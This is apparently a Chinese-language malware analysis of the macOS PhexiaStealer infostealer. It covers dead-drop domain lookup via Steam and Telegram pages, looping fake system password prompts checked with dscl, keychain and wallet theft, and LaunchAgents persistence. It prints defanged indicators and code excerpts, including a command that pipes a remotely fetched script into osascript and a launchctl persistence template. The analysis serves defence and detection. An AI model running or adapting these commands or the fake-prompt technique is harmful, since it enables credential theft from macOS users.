# [sample] macOS 平台 Phexia 窃密木马双死信箱解析与 AppleScript 假密码框实样分析

* **攻击类型**：密码框诱导（双死信箱远程拉取 AppleScript 载荷 + 伪双按钮系统授权假密码框循环校验窃密）
* **活跃时间与地区**：2025 年末由 Moonlock Lab 披露，2026 年 12 月完成本地实样核验 · 面向全球 macOS 桌面用户的恶意投放活动（具体地区分布、感染量与涉案金额未披露）
* **涉事软件与样本**：
  * **主载荷文件名**：`apps.bin`（封装于加密归档 `Phexia.zip`；关联二阶段脚本情报提及 `phexia_stealer.scpt`、`BuildTXD: ad9bc13f...`）
  * **恶意家族**：`PhexiaStealer`
  * **架构与代码签名**：双架构 Universal Fat Mach-O（`x86_64 + arm64`，`101,536` 字节，魔数 `cafebabe00000002`）；`CodeDirectory signing_id=9e410d7320e53cfa145597824b9f6060UBF-55554944d1782379f5233c60914e582ab6e79e25`、`adhoc=true`（无有效签名证书链与 entitlements）
  * **C2 与双死信箱（Dual-DDR）**：
    * Steam 个人主页死信箱：`hxxps://steamcommunity[.]com/id/phefuckxia`（解析 `actual_persona_name` 字段获取活动域名）
    * Telegram 机器人死信箱：`hxxps://t[.]me/phefuckxiabot`（解析 HTML 字段拼接 `hxxp://<domain>/api[.]php?check=1`）
    * 阶段载荷接口：`<activedomain>get[.]php?oid=<BuildTXD>`
  * **持久化模板**：`launchctl load ~/Library/LaunchAgents/com[.]%s[.]gfskjsnghdjsvuxj[.]plist`
  * **样本哈希**：
    * 主载荷 `apps.bin` SHA-256：`7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e`
    * 归档包 `Phexia.zip` SHA-256：`8b36482ca4457ce393e43c9954f27bce8d0bab800497900be526559a1b48be51`
  * **本地样本总库路径**：
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/PhexiaStealer_7a8fc48ce4df_Phexia.zip`
    * `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PhexiaStealer_7a8fc48ce4df4448.bin`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触投递与无窗口加载器启动

* **行为序列与强迫交互**：
  1. 攻击者通过伪造下载站或社工投递通道分发名为 `apps.bin`（`101,536` 字节）的双架构 Universal Fat Mach-O 加载器，兼容 Intel (`x86_64`) 与 Apple Silicon (`arm64`) 机型。
  2. 受害者运行 `apps.bin` 后，该进程不创建任何自有应用窗口、也不在 Dock 栏展示图标，仅作为后台静默加载器通过导入符号 `_system` 与 `libcurl.4` 框架准备执行外部 shell 与网络请求。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：Steam 与 Telegram 双死信箱动态解析与远程脚本执行

* **行为序列与强迫交互**：
  1. 加载器内置 AppleScript 片段，首先向 Telegram 机器人页面 `hxxps://t[.]me/phefuckxiabot` 发起 `curl -s` 请求并通过 `sed` 解析页面 HTML 字段提取活动 C2 域名，并请求 `hxxp://<domain>/api[.]php?check=1`。
  2. 另一段内嵌脚本同步访问 Steam 个人资料页 `hxxps://steamcommunity[.]com/id/phefuckxia`，从 `actual_persona_name` 字段提取活动域名，随后执行 `curl -s <activedomain>get[.]php?oid=<BuildTXD> | osascript`，将远程下发的第二阶段 AppleScript 直接通过管道交付 `/usr/bin/osascript` 无文件落地执行，规避本地静态检测。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（交互文案由远程拉取的阶段脚本在下一阶段动态生成）。

#### 阶段 3：系统授权样式假密码框弹出与本地 `dscl` 循环验密

* **行为序列与强迫交互**：
  1. 依据 Moonlock Lab 披露的 Phexia 家族二阶段脚本（`phexia_stealer.scpt`）及同族行为链，远程脚本通过 `/usr/bin/osascript` 调起高仿 macOS 原生 `SecurityAgent` / 系统偏好设置样式密码弹窗，窗口刻意保留「好 / OK」与「取消 / Cancel」双按钮以及密文回显输入框，借系统更改或账户验证名义降低受害者戒心。
  2. 若受害者点击「取消」，脚本在 15–30 秒内循环重弹窗口阻止跳过；若受害者输入空值或虚假口令，二阶段脚本中的 `on checkPassword(username, pwd)` 函数调用系统命令行工具 `dscl . authonly` 在本地校验口令真实性。
  3. 当本地校验失败时，弹窗切换为递进式错误提示并迫使用户重新输入，直到受害者交出真实可用的 macOS 开机登录密码。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * `apps.bin` 本地静态字节未直接明文留存弹窗话术（由远程 `get[.]php?oid=` 拉取的 AppleScript 动态生成）；依据原档案对 `Phexia` / 同族脚本的转述，假密码框常伪装系统设置或账户验证提示系统偏好设置想要进行更改并要求输入密码以允许此操作（或要求输入登录密码以完成账户验证），本地校验失败时则提示密码错误并重新弹窗索密。

![图 1：步骤 1（核心密码框序列2 初态 · 保留 `Cancel / OK` 伪双按钮的高仿系统授权框）：`PhexiaStealer` 初次弹窗刻意保留「取消」与「好/OK」双按钮模拟真实 macOS `SecurityAgent` 认证框以降低戒心，但点击取消会被循环拦截重弹（画面实景：macOS 系统授权弹窗：锁图标旁写 com.apple.audio.driver2 请求更改，提示输入密码允许此操作，用户名已填 user，密码框为空，底部有 Cancel 与 OK 按钮。）](../../../../assets/samples/macos/ref_lab_objsee_coldroot_daemon_auth.png)

![图 2：步骤 2（核心密码框序列2 递进报错态 · 经本地 `dscl / libpam / CSIdentity` 验密失败后的重输提示框）：当用户留空或尝试输入假密码时，弹窗切换为 `Incorrect password. Please try again. (4/10)` 递进报错态迫使用户交出真实开机口令（画面实景：macOS System Preferences 风格窗口，灰色标题栏下为橙色挂锁图标，文字为 Incorrect password. Please try again. (4/10)，下方蓝色边框密码输入框与蓝色 Continue 按钮。）](../../../../assets/samples/macos/ref_lab_datadog_syspref_pwd_retry_step2.png)

#### 阶段 4：口令回传、钥匙串窃密与 `LaunchAgents` 持久化

* **行为序列与强迫交互**：
  1. 确认密码有效后，窃密脚本利用所得开机口令配合 `security` 等系统工具提取 macOS 钥匙串（Keychain）、浏览器 Cookie 与加密钱包数据，打包外传至双死信箱解析出的活动 C2（并结合 Telegram Bot 通道回传）。
  2. 同时利用随机命名模板写入 `LaunchAgents` 持久化项，通过 `launchctl load` 实现重启后持续调用 `osascript` 驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Mach-O 容器与签名特征**：
  * `apps.bin` 为双架构 Universal Fat Mach-O（魔数 `cafebabe00000002`，体积 `101,536` 字节），包含 `x86_64` 与 `arm64` 两个切片。
  * `CodeDirectory signing_id` 为 `9e410d7320e53cfa145597824b9f6060UBF-55554944d1782379f5233c60914e582ab6e79e25`，`adhoc=true`，`certs=[]`，`entitlements=[]`，无任何合法开发者签名与公证记录。
* **导入符号与内嵌双死信箱脚本实证**：
  * `LC_SYMTAB` 仅导入 `_system` 外部函数符号并链接 `libcurl.4`，所有外部指令及弹窗拉起均经 `system()` 走 shell 执行。
  * 二进制内嵌可读取的 AppleScript 死信箱解析逻辑与持久化模板字符串：
```applescript
set domain to do shell script "curl -s hxxps://t[.]me/phefuckxiabot | sed -n ..."
-- 拼接请求 hxxp://<domain>/api[.]php?check=1
-- 另从 hxxps://steamcommunity[.]com/id/phefuckxia 的 actual_persona_name 字段解析域名
-- 执行远程阶段载荷：
curl -s <activedomain>get[.]php?oid=<BuildTXD> | osascript
```
```bash
# 静态字符串命中 osascript 及 LaunchAgents 持久化模板
launchctl load ~/Library/LaunchAgents/com[.]%s[.]gfskjsnghdjsvuxj[.]plist
```
* **静态与动态取证边界说明**：
  * `apps.bin` 本地字节直接证实了 Universal Fat 架构、临时签名、`_system` 导入、`osascript` 调用、`LaunchAgents` 模板及 Steam/Telegram 双死信箱 URL；而 `phexia_stealer.scpt` 中的 `on checkPassword(username, pwd)`、`dscl . authonly` 本地验密循环及具体弹窗提示文案属于远程拉取阶段（或同族静态脚本情报）的动态执行内容，在本地 `apps.bin` 静态明文中不直接出现。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 本篇为基于本地实样静态逆向与公开情报对照的独立样本档案，原始档案未提供独立外部网页报告 URL（背景情报引自 2025 年末 Moonlock Lab 对 Phexia 窃密木马的披露及 Objective-See `Phexia.zip` 样本集；关联主事件线索：Odyssey 与 MacSync 窃密器结合 ClickFix 与 SwiftUI 假弹窗接管 macOS 窃密市场）。
* **真实下载样本**：
  * 主载荷 `apps.bin` SHA-256：`7a8fc48ce4df4448b91a1e6b66410cca6993ac072cb12860b9cfa6438b25ed8e`
  * 加密归档包 `Phexia.zip` SHA-256：`8b36482ca4457ce393e43c9954f27bce8d0bab800497900be526559a1b48be51`
  * 本地样本总库归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/PhexiaStealer_7a8fc48ce4df_Phexia.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/PhexiaStealer_7a8fc48ce4df4448.bin`
  * 本地原始解包路径：`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7a8fc48ce4df4448\apps.bin`、`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\objective_see\Phexia.zip`
